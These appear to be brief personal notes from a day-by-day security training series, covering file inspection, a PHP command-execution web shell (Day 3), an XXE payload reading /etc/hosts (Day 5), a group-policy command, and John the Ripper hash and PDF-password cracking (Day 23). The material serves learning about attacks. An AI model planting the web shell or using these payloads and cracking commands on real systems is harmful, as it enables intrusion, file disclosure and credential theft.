# Day 1
file: file command is used to know about the file

exiftool to know the details about the file

# Day 3

RCE (Remote Code Execution) php script:

```
html
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="text" name="command" autofocus id="command" size="50">
<input type="submit" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['command'])) 
    {
        system($_GET['command'] . ' 2>&1'); 
    }
?>
</pre>
</body>
</html>

```
Can store as shell.php and after executing we can run terminal commands as we want.

# Day 5

XML External Entity (XXE) script to verify if xxe is possible or not.
```
<!--?xml version="1.0" ?--> 
<!DOCTYPE foo [<!ENTITY payload SYSTEM "/etc/hosts"> ]> 
<wishlist> 
	<user_id>1</user_id> 
	<item> 
		<product_id>&payload;</product_id> 
	</item> 
</wishlist>
```

# Day 15: AD
Get-GPO -All = to view group policy

# Day 23 : Hash Cracking

```
john --format=raw-sha256 --wordlist=/usr/share/wordlists/rockyou.txt hash1.txt
john --format=raw-sha256 --rules=wordlist --wordlist=/usr/share/wordlists/rockyou.txt hash1.txt
/opt/john/*2john*
pdf2john.pl private.pdf > pdf.hash
john --rules=single --wordlist=wordlist.txt pdf.hash
```

